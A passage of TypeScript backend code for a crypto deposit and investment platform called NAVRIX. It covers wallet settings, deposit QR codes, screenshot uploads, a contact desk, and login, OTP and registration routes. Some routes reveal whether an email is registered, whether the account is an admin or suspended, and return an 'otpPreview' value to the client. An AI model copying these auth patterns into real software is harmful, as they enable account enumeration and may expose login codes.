    paymentInstructions:
      'Send Native Bitcoin (BTC) to this SegWit address. Requires 3 blockchain network confirmations.',
    minDeposit: 50,
    maxDeposit: 250000,
    isActive: true,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  },
  {
    id: 'wallet-eth',
    name: 'Ethereum (ETH Native)',
    symbol: 'ETH',
    network: 'ETH',
    walletAddress: '0x71C836e4b3708D59F0469611D30eE2090F8e312A',
    paymentInstructions:
      'Send native ETH directly to this receiving treasury address. Requires 12 network block confirmations.',
    minDeposit: 50,
    maxDeposit: 100000,
    isActive: true,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  },
];

const DEFAULT_MARKET_SYMBOLS: MarketSymbolConfig[] = [
  {
    symbol: 'BTCUSDT',
    name: 'Bitcoin',
    baseAsset: 'BTC',
    quoteAsset: 'USDT',
    stream: 'btcusdt@ticker',
    isActive: true,
    displayOrder: 1,
  },
  {
    symbol: 'BNBUSDT',
    name: 'BNB',
    baseAsset: 'BNB',
    quoteAsset: 'USDT',
    stream: 'bnbusdt@ticker',
    isActive: true,
    displayOrder: 2,
  },
  {
    symbol: 'ETHUSDT',
    name: 'Ethereum',
    baseAsset: 'ETH',
    quoteAsset: 'USDT',
    stream: 'ethusdt@ticker',
    isActive: true,
    displayOrder: 3,
  },
  {
    symbol: 'SOLUSDT',
    name: 'Solana',
    baseAsset: 'SOL',
    quoteAsset: 'USDT',
    stream: 'solusdt@ticker',
    isActive: true,
    displayOrder: 4,
  },
];

async function getPlatformWallets(): Promise<PlatformWalletConfig[]> {
  try {
    const row = await prisma.systemSetting.findUnique({
      where: { key: 'PLATFORM_PAYMENT_WALLETS' },
    });
    if (row && row.value) {
      const parsed = JSON.parse(row.value);
      if (Array.isArray(parsed) && parsed.length > 0) {
        return parsed;
      }
    }
  } catch (err) {
    console.warn('[WALLETS] Failed to parse PLATFORM_PAYMENT_WALLETS from DB:', err);
  }
  // Initialize default if not found
  try {
    await prisma.systemSetting.upsert({
      where: { key: 'PLATFORM_PAYMENT_WALLETS' },
      update: {},
      create: {
        key: 'PLATFORM_PAYMENT_WALLETS',
        value: JSON.stringify(DEFAULT_PLATFORM_WALLETS),
        category: 'FINANCIAL',
        isPublic: true,
        description: 'Multi-network platform receiving wallet addresses and payment instructions',
      },
    });
  } catch {
    // Ignore upsert error
  }
  return DEFAULT_PLATFORM_WALLETS;
}

async function savePlatformWallets(wallets: PlatformWalletConfig[], adminId?: string) {
  const jsonStr = JSON.stringify(wallets);
  await prisma.systemSetting.upsert({
    where: { key: 'PLATFORM_PAYMENT_WALLETS' },
    update: {
      value: jsonStr,
      updatedById: adminId || null,
      updatedAt: new Date(),
    },
    create: {
      key: 'PLATFORM_PAYMENT_WALLETS',
      value: jsonStr,
      category: 'FINANCIAL',
      isPublic: true,
      description: 'Multi-network platform receiving wallet addresses and payment instructions',
      updatedById: adminId || null,
    },
  });
}

async function getActivePlatformWallets(): Promise<PlatformWalletConfig[]> {
  const wallets = await getPlatformWallets();
  return wallets.filter((w) => w.isActive);
}

async function getDefaultPlatformWallet(): Promise<PlatformWalletConfig> {
  const active = await getActivePlatformWallets();
  return active.find((w) => w.isDefault) || active[0] || DEFAULT_PLATFORM_WALLETS[0];
}

async function getMarketDataConfig(): Promise<{
  symbols: MarketSymbolConfig[];
  wsBaseUrl: string;
  provider: string;
}> {
  let symbols = DEFAULT_MARKET_SYMBOLS;
  let wsBaseUrl = 'wss://stream.binance.com:9443/ws';
  try {
    const row = await prisma.systemSetting.findUnique({
      where: { key: 'MARKET_DATA_SYMBOLS' },
    });
    if (row && row.value) {
      const parsed = JSON.parse(row.value);
      if (Array.isArray(parsed) && parsed.length > 0) {
        symbols = parsed;
      }
    }
    const wsRow = await prisma.systemSetting.findUnique({
      where: { key: 'MARKET_DATA_WS_URL' },
    });
    if (wsRow && wsRow.value) {
      wsBaseUrl = wsRow.value.trim();
    }
  } catch (err) {
    console.warn('[MARKET_DATA] Failed to parse MARKET_DATA_SYMBOLS from DB:', err);
  }
  return {
    symbols,
    wsBaseUrl,
    provider: 'Binance Live Ticker Stream',
  };
}

async function saveMarketDataConfig(
  symbols: MarketSymbolConfig[],
  wsBaseUrl?: string,
  adminId?: string,
) {
  const jsonStr = JSON.stringify(symbols);
  await prisma.systemSetting.upsert({
    where: { key: 'MARKET_DATA_SYMBOLS' },
    update: {
      value: jsonStr,
      updatedById: adminId || null,
      updatedAt: new Date(),
    },
    create: {
      key: 'MARKET_DATA_SYMBOLS',
      value: jsonStr,
      category: 'MARKET_DATA',
      isPublic: true,
      description: 'Configured market data symbols and live WebSocket streams',
      updatedById: adminId || null,
    },
  });
  if (wsBaseUrl) {
    await prisma.systemSetting.upsert({
      where: { key: 'MARKET_DATA_WS_URL' },
      update: {
        value: wsBaseUrl.trim(),
        updatedById: adminId || null,
        updatedAt: new Date(),
      },
      create: {
        key: 'MARKET_DATA_WS_URL',
        value: wsBaseUrl.trim(),
        category: 'MARKET_DATA',
        isPublic: true,
        description: 'Live market data WebSocket provider base URL',
        updatedById: adminId || null,
      },
    });
  }
}

function resolveNetworkLabel(network: string, token: string) {
  const norm = (network || '').toUpperCase();
  if (norm.includes('TRC') || norm === 'TRON') return 'TRON (TRC-20)';
  if (norm.includes('ERC') || norm === 'ETHEREUM') return 'Ethereum (ERC-20)';
  if (norm === 'BTC' || norm.includes('BITCOIN')) return 'Bitcoin (Native)';
  if (norm === 'ETH') return 'Ethereum (Native)';
  if (norm.includes('BEP') || norm.includes('BSC') || norm.includes('BNB'))
    return 'BNB Smart Chain (BEP-20)';
  return `${token} (${network})`;
}

async function buildDepositQrPayload(
  receivingAddress: string,
  amount?: string,
  token = 'USDT',
  network = 'BNB_SMART_CHAIN',
  customInstructions?: string,
) {
  const qrDataUrl = await QRCode.toDataURL(receivingAddress, {
    errorCorrectionLevel: 'M',
    margin: 2,
    width: 280,
    color: { dark: '#090D16', light: '#FFFFFF' },
  });
  return {
    qrContent: receivingAddress,
    qrDataUrl,
    token,
    network,
    networkLabel: resolveNetworkLabel(network, token),
    receivingAddress,
    amount: amount || null,
    warning: customInstructions || BLOCKCHAIN_DEFAULTS.networkWarning,
    reviewNotice: BLOCKCHAIN_DEFAULTS.reviewSlaNotice,
  };
}

function formatDepositRecord(deposit: any) {
  return {
    depositUid: deposit.depositUid,
    requestedAmount: deposit.requestedAmount.toFixed(2),
    verifiedAmount: deposit.verifiedAmount ? deposit.verifiedAmount.toFixed(2) : null,
    token: deposit.token,
    network: deposit.network,
    networkLabel: resolveNetworkLabel(deposit.network, deposit.token),
    receivingAddress: deposit.receivingAddress,
    planCode: deposit.planCode,
    status: deposit.status,
    submittedAt: deposit.submittedAt,
    submittedTxTime: deposit.submission?.submittedTxTime || null,
    reviewDeadline: deposit.reviewDeadline,
    reviewedAt: deposit.reviewedAt,
    rejectionReason: deposit.rejectionReason,
    expiresAt: deposit.expiresAt,
    createdAt: deposit.createdAt,
    hasScreenshot: Boolean(deposit.submission?.screenshotStorageKey),
    transactionHash: deposit.submission?.transactionHash || null,
    notes: deposit.submission?.notes || null,
    blockchainVerification: deposit.blockchainTx
      ? {
          transactionHash: deposit.blockchainTx.transactionHash,
          mode: deposit.blockchainTx.verificationMode,
          isValid: deposit.blockchainTx.isValid,
          txSucceeded: deposit.blockchainTx.txSucceeded,
          actualAmount: deposit.blockchainTx.tokenAmount
            ? deposit.blockchainTx.tokenAmount.toFixed(2)
            : null,
          fromAddress: deposit.blockchainTx.fromAddress,
          toAddress: deposit.blockchainTx.toAddress,
          tokenContract: deposit.blockchainTx.tokenContract,
          blockNumber: deposit.blockchainTx.blockNumber
            ? deposit.blockchainTx.blockNumber.toString()
            : null,
          confirmationCount: deposit.blockchainTx.confirmationCount,
          failureCode: deposit.blockchainTx.failureCode,
          failureReason: deposit.blockchainTx.failureReason,
          verifiedAt: deposit.blockchainTx.verifiedAt,
        }
      : null,
    investment: deposit.investment
      ? {
          investmentUid: deposit.investment.investmentUid,
          principalAmount: deposit.investment.principalAmount.toFixed(2),
          interestRate: deposit.investment.interestRate.toFixed(2),
          interestModel: deposit.investment.interestModel,
          status: deposit.investment.status,
          maturityDate: deposit.investment.maturityDate,
        }
      : null,
  };
}

const PRIVATE_UPLOAD_DIR = path.resolve(
  __dirname,
  '..',
  process.env.PRIVATE_UPLOAD_DIR || './storage/private-screenshots',
);

function detectImageMagicBytes(buf: Buffer): string | null {
  if (buf.length < 12) return null;
  if (buf[0] === 0x89 && buf[1] === 0x50 && buf[2] === 0x4e && buf[3] === 0x47) return 'image/png';
  if (buf[0] === 0xff && buf[1] === 0xd8 && buf[2] === 0xff) return 'image/jpeg';
  if (
    buf.subarray(0, 4).toString('ascii') === 'RIFF' &&
    buf.subarray(8, 12).toString('ascii') === 'WEBP'
  )
    return 'image/webp';
  return null;
}

async function savePaymentScreenshot(file: { buffer: Buffer }) {
  const mimeMap: Record<string, string> = {
    'image/png': 'png',
    'image/jpeg': 'jpg',
    'image/webp': 'webp',
  };
  const detected = detectImageMagicBytes(file.buffer);
  if (!detected || !mimeMap[detected]) {
    throw new ApiError(
      'INVALID_SCREENSHOT_FORMAT',
      'Only valid PNG, JPEG, or WebP images are permitted.',
      400,
    );
  }
  const storageKey = `${crypto.randomUUID()}.${mimeMap[detected]}`;
  await fsPromises.mkdir(PRIVATE_UPLOAD_DIR, { recursive: true });
  await fsPromises.writeFile(path.join(PRIVATE_UPLOAD_DIR, storageKey), file.buffer);
  return {
    storageKey,
    mimeType: detected,
    sizeBytes: file.buffer.length,
  };
}

function decodeBase64Screenshot(raw?: unknown): { buffer: Buffer } | null {
  if (!raw || typeof raw !== 'string') return null;
  const trimmed = raw.trim();
  if (!trimmed) return null;
  const commaIdx = trimmed.indexOf(',');
  const b64 = trimmed.startsWith('data:') && commaIdx > 0 ? trimmed.slice(commaIdx + 1) : trimmed;
  try {
    const buffer = Buffer.from(b64, 'base64');
    if (buffer.length === 0 || buffer.length > 6 * 1024 * 1024) return null;
    return { buffer };
  } catch {
    return null;
  }
}

const router = express.Router();

router.get(
  '/health',
  asyncHandler(async (_req, res) => {
    const rawDb = process.env.DATABASE_URL || '';
    const maskedTarget = rawDb.replace(/:\/\/([^:]+):([^@]+)@/, '://$1:****@');
    return sendSuccess(res, {
      status: 'ok',
      service: 'navrix-unified-node-server',
      port: PORT,
      databaseEngine: 'mysql',
      databaseMode: 'MYSQL_CONNECTED',
      databaseTarget: maskedTarget,
      blockchainMode: process.env.BLOCKCHAIN_MODE || 'MOCK',
      timestamp: new Date().toISOString(),
    });
  }),
);

router.get(
  '/auth/config',
  asyncHandler(async (_req, res) => {
    const rawCid = process.env.GOOGLE_CLIENT_ID || process.env.NEXT_PUBLIC_GOOGLE_CLIENT_ID || '';
    const isRealGoogleCid =
      rawCid.endsWith('.apps.googleusercontent.com') &&
      !rawCid.includes('your-') &&
      !rawCid.includes('placeholder');

    return sendSuccess(res, {
      googleClientId: isRealGoogleCid ? rawCid : null,
      googleOAuthMode: isRealGoogleCid ? 'LIVE' : 'CHOOSER',
      smtpConfigured: isSmtpConfigured(),
    });
  }),
);

// Public Institutional Relations Inquiry Dispatch (Rate-limited + Honeypot + SMTP Routing)
const contactInquiryRateBuckets = new Map<string, number[]>();
const CONTACT_RATE_WINDOW_MS = 15 * 60 * 1000;
const CONTACT_RATE_MAX = 5;

const CONTACT_DESK_EMAIL_MAP: Record<string, { email: string; label: string }> = {
  'Institutional Treasury Onboarding': {
    email: 'institutional@navrixplatform.com',
    label: 'Institutional & Treasury Desk',
  },
  'Ecosystem Partnerships': {
    email: 'partners@navrixplatform.com',
    label: 'BD & Integration (Ecosystem Partnerships)',
  },
  'Compliance & Governance': {
    email: 'compliance@navrixplatform.com',
    label: 'Legal, Compliance & Audit Desk',
  },
  'Academy & Prop Relations': {
    email: 'academy@navrixplatform.com',
    label: 'Cohort & Academy Relations Desk',
  },
};

const VALID_PARTICIPANT_PROFILES = new Set([
  'Private / Family Treasury',
  'Individual USDT Allocator',
  'Trading Engine / Quant Team',
  'Prop Trader / Educator',
]);

router.post(
  '/contact/inquiries',
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const now = Date.now();
    const recent = (contactInquiryRateBuckets.get(meta.ipAddress) || []).filter(
      (ts) => now - ts < CONTACT_RATE_WINDOW_MS,
    );
    if (recent.length >= CONTACT_RATE_MAX) {
      throw new ApiError(
        'RATE_LIMIT_EXCEEDED',
        'Too many inquiry dispatches from this network. Please wait a few minutes and try again.',
        429,
      );
    }

    const honeypot = String(req.body?.website ?? '').trim();
    if (honeypot.length > 0) {
      throw new ApiError('SPAM_DETECTED', 'Unable to validate inquiry submission.', 400);
    }

    const name = String(req.body?.name ?? '').trim();
    const email = String(req.body?.email ?? '')
      .trim()
      .toLowerCase();
    const profile = String(req.body?.profile ?? '').trim();
    const scope = String(req.body?.scope ?? '').trim();
    const message = String(req.body?.message ?? '').trim();

    if (name.length < 2 || name.length > 120) {
      throw new ApiError(
        'VALIDATION_ERROR',
        'Please provide your full name (2–120 characters).',
        400,
      );
    }

    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
    if (!emailRegex.test(email) || email.length > 160) {
      throw new ApiError(
        'VALIDATION_ERROR',
        'Please enter a valid work or treasury email address.',
        400,
      );
    }

    if (!VALID_PARTICIPANT_PROFILES.has(profile)) {
      throw new ApiError('VALIDATION_ERROR', 'Please select a valid participant profile.', 400);
    }

    const targetDesk = CONTACT_DESK_EMAIL_MAP[scope];
    if (!targetDesk) {
      throw new ApiError('VALIDATION_ERROR', 'Please select a valid routing desk.', 400);
    }

    if (message.length < 15 || message.length > 3000) {
      throw new ApiError(
        'VALIDATION_ERROR',
        'Please share your mandate or partnership brief (15–3000 characters).',
        400,
      );
    }

    recent.push(now);
    contactInquiryRateBuckets.set(meta.ipAddress, recent);

    const referenceCode = `NVX-DESK-${crypto.randomInt(100000, 1000000)}`;
    const baseUrl = getPublicPortalBaseUrl();

    const deskHtml = renderInstitutionalEmail({
      badge: 'Institutional Inquiry Dispatch',
      badgeColor: '#f5b82e',
      title: `New Brief: ${scope}`,
      subtitle: `Reference ${referenceCode} · Routed to ${targetDesk.email}`,
      greeting: `Attention ${targetDesk.label},`,
      introHtml:
        'A new institutional onboarding or partnership brief was submitted through the NAVRIX Relations Desk.',
      rows: [
        { label: 'Ticket Reference', value: referenceCode, mono: true, accent: '#f5b82e' },
        { label: 'Designated Desk', value: targetDesk.email, mono: true },
        { label: 'Sender Name', value: name },
        { label: 'Work / Treasury Email', value: email, mono: true },
        { label: 'Participant Profile', value: profile },
        { label: 'Routing Scope', value: scope },
      ],
      highlightBoxHtml: `
        <div style="margin:18px 0;padding:16px 18px;border-radius:12px;background:#0b1322;border:1px solid rgba(245,184,46,0.28);">
          <div style="font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:0.08em;color:#f5b82e;margin-bottom:8px;">
            Mandate / Partnership Brief
          </div>
          <div style="font-size:13px;line-height:1.65;color:#e2e8f0;white-space:pre-wrap;">${escapeHtml(message)}</div>
        </div>
      `,
      ctaLabel: 'Open NAVRIX Relations Portal',
      ctaUrl: `${baseUrl}/contact`,
      footerNote: `Dispatched with requester Reply-To (${email}) from IP ${meta.ipAddress}. SLA target: < 24h.`,
    });

    const requesterAckHtml = renderInstitutionalEmail({
      badge: 'Inquiry Logged · < 24h SLA',
      badgeColor: '#34d399',
      title: 'Your Institutional Brief Has Been Logged',
      subtitle: `Reference ${referenceCode} · ${targetDesk.label}`,
      greeting: `Dear ${name},`,
      introHtml: `Thank you for reaching out to <strong>${BRAND_CONFIG.name}</strong>. Your brief has been routed to <strong>${escapeHtml(targetDesk.email)}</strong> (${escapeHtml(scope)}). A specialist coordinator will respond within one business day.`,
      rows: [
        { label: 'Ticket Reference', value: referenceCode, mono: true, accent: '#f5b82e' },
        { label: 'Assigned Desk', value: targetDesk.email, mono: true },
        { label: 'Participant Profile', value: profile },
        { label: 'Target Response SLA', value: '< 24 Hours (Business Day)', accent: '#34d399' },
      ],
      ctaLabel: 'Explore S.E.R.P.O. Governance',
      ctaUrl: `${baseUrl}/about`,
      footerNote:
        'Do not reply with private keys or seed phrases. NAVRIX operates strictly on non-custodial verification.',
    });

    let deliveredVia: 'SMTP' | 'DEV_PREVIEW' = 'DEV_PREVIEW';
    if (isSmtpConfigured()) {
      const sentToDesk = await dispatchHtmlEmail({
        to: [targetDesk.email, DEFAULT_ADMIN_ALERT_EMAIL],
        subject: `[NAVRIX Desk · ${referenceCode}] ${scope} — ${name}`,
        html: deskHtml,
        replyTo: email,
      });

      if (!sentToDesk) {
        throw new ApiError(
          'EMAIL_DELIVERY_FAILED',
          'Our dispatch mail gateway is temporarily unavailable. Please email your selected desk directly or retry shortly.',
          502,
        );
      }

      dispatchHtmlEmail({
        to: email,
        subject: `[${BRAND_CONFIG.name}] Inquiry Logged (${referenceCode}) — ${scope}`,
        html: requesterAckHtml,
      }).catch(() => undefined);

      deliveredVia = 'SMTP';
    } else if (process.env.NODE_ENV === 'production') {
      throw new ApiError(
        'MAIL_SERVICE_UNCONFIGURED',
        'Mail transport is not active in this environment. Please contact your designated desk email directly.',
        503,
      );
    } else {
      console.log(
        `\n📩 [NAVRIX CONTACT DISPATCH PREVIEW] Ref: ${referenceCode} | Desk: ${targetDesk.email} | From: ${name} <${email}> | Profile: ${profile}\n`,
      );
    }

    return sendSuccess(
      res,
      {
        referenceCode,
        name,
        scope,
        deskEmail: targetDesk.email,
        deliveredVia,
      },
      201,
    );
  }),
);

// Live DB email existence check
router.post(
  '/auth/check-email',
  asyncHandler(async (req, res) => {
    const rawEmail = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    if (!rawEmail || !rawEmail.includes('@')) {
      return sendSuccess(res, { exists: false });
    }

    const user = await prisma.user.findUnique({
      where: { email: rawEmail },
      select: {
        name: true,
        emailVerified: true,
        passwordHash: true,
        googleId: true,
        role: true,
        status: true,
      },
    });

    if (!user) {
      return sendSuccess(res, { exists: false });
    }

    return sendSuccess(res, {
      exists: true,
      emailVerified: user.emailVerified,
      hasPassword: Boolean(user.passwordHash),
      hasGoogle: Boolean(user.googleId),
      accountName: user.name.split(' ')[0] || 'Investor',
      isAdmin: isAdminRole(user.role),
      isSuspended: user.status === UserStatus.SUSPENDED,
    });
  }),
);

// Real-time Referral Code Verification for Registration Preview
router.get(
  '/auth/check-referral/:code',
  asyncHandler(async (req, res) => {
    const rawCode = String(req.params.code || '').trim();
    if (!rawCode) {
      return sendSuccess(res, { valid: false, message: 'No referral code provided.' });
    }

    const referrer = await prisma.user.findFirst({
      where: {
        OR: [{ referralCode: rawCode }, { publicUid: rawCode }],
      },
      select: {
        publicUid: true,
        name: true,
        referralCode: true,
        status: true,
      },
    });

    if (!referrer || referrer.status !== UserStatus.ACTIVE) {
      return sendSuccess(res, { valid: false, message: 'Invalid or inactive referral code.' });
    }

    const firstName = referrer.name.split(' ')[0] || 'Affiliate';
    const lastInitial = referrer.name.split(' ')[1]?.[0]
      ? ` ${referrer.name.split(' ')[1][0]}.`
      : '';

    return sendSuccess(res, {
      valid: true,
      referralCode: referrer.referralCode,
      referrerUid: referrer.publicUid,
      referrerName: `${firstName}${lastInitial}`,
    });
  }),
);

// Login with email & password — specific error codes & unverified OTP fallback
router.post(
  '/auth/login',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    const password = String(req.body?.password || '');

    if (!email || !email.includes('@')) {
      return sendError(res, 'INVALID_EMAIL', 'Please enter a valid email address.', 400);
    }
    if (!password) {
      return sendError(res, 'PASSWORD_REQUIRED', 'Please enter your password.', 400);
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(
        res,
        'EMAIL_NOT_REGISTERED',
        `No account is registered with "${email}". Please check the email or create a new account.`,
        404,
      );
    }

    if (user.lockedUntil && user.lockedUntil > new Date()) {
      const minsLeft = Math.max(1, Math.ceil((user.lockedUntil.getTime() - Date.now()) / 60_000));
      return sendError(
        res,
        'ACCOUNT_TEMPORARILY_LOCKED',
        `Too many failed sign-in attempts. Your account is locked for ${minsLeft} more minute(s).`,
        429,
      );
    }

    if (user.status === UserStatus.SUSPENDED) {
      return sendError(
        res,
        'ACCOUNT_SUSPENDED',
        'Your account is currently suspended. Please contact compliance support.',
        403,
      );
    }
    if (user.status === UserStatus.ADMIN_TERMINATED) {
      return sendError(
        res,
        'ACCOUNT_ADMIN_TERMINATED',
        'Your account access has been terminated by platform administration. Contact support regarding any settlement.',
        403,
      );
    }

    if (user.status === UserStatus.DELETED || user.status === UserStatus.DELETION_PROCESSING) {
      return sendError(
        res,
        'ACCOUNT_PERMANENTLY_CLOSED',
        'This NAVRIX account has been permanently closed.',
        403,
      );
    }

    if (!user.passwordHash) {
      return sendError(
        res,
        'GOOGLE_ACCOUNT_ONLY',
        'This email is linked to Google Sign-In and has no password set yet. Click "Google" below or use "Forgot password?" to set a password.',
        400,
      );
    }

    let valid = await bcrypt.compare(password, user.passwordHash);
    if (!valid && password.trim() !== password) {
      // Gracefully handle accidental leading/trailing whitespace introduced by mobile virtual keyboards or clipboard copy-paste
      valid = await bcrypt.compare(password.trim(), user.passwordHash);
    }
    if (!valid) {
      const nextCount = user.failedLoginCount + 1;
      const shouldLock = nextCount >= 5;
      await prisma.user.update({
        where: { id: user.id },
        data: {
          failedLoginCount: nextCount,
          lockedUntil: shouldLock ? new Date(Date.now() + 15 * 60_000) : user.lockedUntil,
        },
      });
      const remaining = Math.max(0, 5 - nextCount);
      return sendError(
        res,
        'PASSWORD_MISMATCH',
        shouldLock
          ? 'Incorrect password. Account locked for 15 minutes due to multiple failed attempts.'
          : `Incorrect password. Please double-check your password (${remaining} attempt${remaining === 1 ? '' : 's'} remaining before temporary lock).`,
        401,
      );
    }

    // If account email is not verified yet, send a 6-digit OTP and prompt verification!
    if (!user.emailVerified) {
      const otpDispatch = await createAndSendUserOtp({
        userId: user.id,
        email: user.email,
        name: user.name,
        tokenType: 'EMAIL_VERIFY_OTP',
        purpose: 'VERIFY_EMAIL',
        expiresMinutes: 10,
      });

      return sendSuccess(res, {
        requiresVerification: true,
        email: user.email,
        maskedEmail: maskEmail(user.email),
        message: 'Please verify your email with the 6-digit code we just sent.',
        otpPreview: otpDispatch.otpPreview,
      });
    }

    const meta = getRequestMeta(req);
    await prisma.user.update({
      where: { id: user.id },
      data: {
        failedLoginCount: 0,
        lockedUntil: null,
        lastLoginAt: new Date(),
      },
    });

    if (
      user.status === UserStatus.PENDING_DELETION ||
      user.status === UserStatus.AWAITING_SETTLEMENT
    ) {
      const delStatus = await getPendingDeletionStatus(prisma, user.id);
      if (delStatus.accountStatus === UserStatus.DELETED) {
        return sendError(
          res,
          'ACCOUNT_PERMANENTLY_CLOSED',
          'Your recovery period has expired and this account has been permanently closed.',
          403,
        );
      }
      const recTokens = await issueSessionAndSetCookie(res, user, meta, undefined, 'RECOVERY_ONLY');
      return sendSuccess(res, {
        accessToken: recTokens.accessToken,
        user: { ...toPublicUser(user), status: delStatus.accountStatus },
        accountDeletion: delStatus,
      });
    }

    if (isAdminRole(user.role)) {
      await recordAudit({
        adminId: user.id,
        actorRole: user.role,
        action: AuditAction.ADMIN_LOGIN,
        targetType: 'USER',
        targetId: user.publicUid,
        ipAddress: meta.ipAddress,
        userAgent: meta.userAgent,
        requestId: meta.requestId,
      });
    }

    const tokens = await issueSessionAndSetCookie(res, user, meta);
    return sendSuccess(res, {
      accessToken: tokens.accessToken,
      user: toPublicUser(user),
    });
  }),
);

// Passwordless Email OTP Sign-In: Request 6-digit OTP
router.post(
  '/auth/send-login-otp',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    if (!email || !email.includes('@')) {
      return sendError(res, 'INVALID_EMAIL', 'Enter a valid email address.', 400);
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(
        res,
        'EMAIL_NOT_REGISTERED',
        `No account found for "${email}". Please create an account first.`,
        404,
      );
    }
    if (user.status === UserStatus.SUSPENDED) {
      return sendError(res, 'ACCOUNT_SUSPENDED', 'Your account is suspended.', 403);
    }
    if (user.status === UserStatus.ADMIN_TERMINATED) {
      return sendError(
        res,
        'ACCOUNT_ADMIN_TERMINATED',
        'Your account access has been terminated by platform administration.',
        403,
      );
    }
    if (user.status === UserStatus.DELETED || user.status === UserStatus.DELETION_PROCESSING) {
      return sendError(
        res,
        'ACCOUNT_PERMANENTLY_CLOSED',
        'This account has been permanently closed.',
        403,
      );
    }

    const otpDispatch = await createAndSendUserOtp({
      userId: user.id,
      email: user.email,
      name: user.name,
      tokenType: 'LOGIN_OTP',
      purpose: 'LOGIN_OTP',
      expiresMinutes: 10,
    });

    return sendSuccess(res, {
      otpSent: true,
      email: user.email,
      maskedEmail: maskEmail(user.email),
      expiresInSeconds: 600,
      otpPreview: otpDispatch.otpPreview,
    });
  }),
);

// Passwordless Email OTP Sign-In: Verify 6-digit OTP
router.post(
  '/auth/verify-login-otp',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    const otp = String(req.body?.otp || '').replace(/\D/g, '');

    if (!email || otp.length !== 6) {
      return sendError(res, 'INVALID_OTP_FORMAT', 'Please enter the complete 6-digit code.', 400);
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(res, 'EMAIL_NOT_REGISTERED', 'Account not found.', 404);
    }

    const expectedHash = hashOtpForUser(user.id, 'LOGIN_OTP', otp);
    const authToken = await prisma.authToken.findUnique({
      where: { tokenHash: expectedHash },
    });

    if (
      !authToken ||
      authToken.userId !== user.id ||
      authToken.usedAt ||
      authToken.expiresAt < new Date()
    ) {
      return sendError(
        res,
        'INVALID_OR_EXPIRED_OTP',
        'Invalid or expired 6-digit code. Please double-check or request a new code.',
        400,
      );
    }

    const now = new Date();
    const updatedUser = await prisma.user.update({
      where: { id: user.id },
      data: {
        emailVerified: true,
        emailVerifiedAt: user.emailVerifiedAt || now,
        failedLoginCount: 0,
        lockedUntil: null,
        lastLoginAt: now,
      },
    });

    await prisma.authToken.update({
      where: { id: authToken.id },
      data: { usedAt: now },
    });

    const meta = getRequestMeta(req);
    if (
      updatedUser.status === UserStatus.PENDING_DELETION ||
      updatedUser.status === UserStatus.AWAITING_SETTLEMENT
    ) {
      const delStatus = await getPendingDeletionStatus(prisma, updatedUser.id);
      if (delStatus.accountStatus === UserStatus.DELETED) {
        return sendError(
          res,
          'ACCOUNT_PERMANENTLY_CLOSED',
          'Your recovery period has expired and this account has been permanently closed.',
          403,
        );
      }
      const recTokens = await issueSessionAndSetCookie(
        res,
        updatedUser,
        meta,
        undefined,
        'RECOVERY_ONLY',
      );
      return sendSuccess(res, {
        accessToken: recTokens.accessToken,
        user: { ...toPublicUser(updatedUser), status: delStatus.accountStatus },
        accountDeletion: delStatus,
      });
    }
    const tokens = await issueSessionAndSetCookie(res, updatedUser, meta);
    return sendSuccess(res, {
      accessToken: tokens.accessToken,
      user: toPublicUser(updatedUser),
    });
  }),
);

// Manual Registration -> Creates User + Wallet + Compliance & Sends 6-Digit Email OTP
router.post(
  '/auth/register',
  asyncHandler(async (req, res) => {
    const {
      name,
      email: rawEmail,
      password,
      phone,
      country,
      acceptTerms,
      referralCode,
      ref,
    } = req.body || {};

    if (!acceptTerms) {
      return sendError(
        res,
        'TERMS_NOT_ACCEPTED',
        'Please accept the Terms of Service & Risk Disclosure to continue.',
        400,
      );
    }

    const cleanName = String(name || '').trim();
    const email = String(rawEmail || '')
      .trim()
      .toLowerCase();

    if (cleanName.length < 2) {
      return sendError(res, 'INVALID_NAME', 'Full name must be at least 2 characters.', 400);
    }
    if (!email || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
      return sendError(res, 'INVALID_EMAIL', 'Please enter a valid email address.', 400);
    }

    const pwdCheck = passwordPolicySchema.safeParse(password);
    if (!pwdCheck.success) {
      return sendError(
        res,
        'WEAK_PASSWORD',
        pwdCheck.error.issues[0]?.message ||
          'Password must be 8+ chars with uppercase, lowercase, and a number.',
        400,
      );
    }

    const existing = await prisma.user.findUnique({ where: { email } });
    if (existing) {
      return sendError(
        res,
        'EMAIL_ALREADY_REGISTERED',
        `An account with "${email}" already exists in our database. Please sign in instead or reset your password.`,
        409,
      );
    }

    // Resolve optional referrer
    const rawRefCode = String(referralCode || ref || '').trim();
    let referredById: string | null = null;
    if (rawRefCode) {
      const refUser = await prisma.user.findFirst({
        where: {
          OR: [{ referralCode: rawRefCode }, { publicUid: rawRefCode }],
        },
        select: { id: true, status: true },
      });
      if (refUser && refUser.status === UserStatus.ACTIVE) {
        referredById = refUser.id;
      }
    }

    const passwordHash = await bcrypt.hash(password, 12);
    const now = new Date();

    const createdUser = await prisma.$transaction(async (tx) => {
      const publicUid = await nextReadableUid(tx, 'USR', false);
      const userReferralCode = await generateUniqueReferralCode(tx, publicUid);
      return tx.user.create({
        data: {
          publicUid,
          name: cleanName,
          email,
          phone: phone ? String(phone).trim() || null : null,
          passwordHash,
          referralCode: userReferralCode,
          referredById,
          role: UserRole.USER,
          status: UserStatus.ACTIVE,
          emailVerified: false,
          wallets: {
            create: {
              asset: 'USDT',
              availableBalance: new Prisma.Decimal(0),
              lockedBalance: new Prisma.Decimal(0),
              investedBalance: new Prisma.Decimal(0),
              pendingWithdrawal: new Prisma.Decimal(0),
            },
          },
          complianceProfile: {
            create: {
              country: country ? String(country).trim() || null : null,
              termsAcceptedAt: now,
              privacyAcceptedAt: now,
              riskDisclosureAcceptedAt: now,
            },
          },
        },
      });
    });

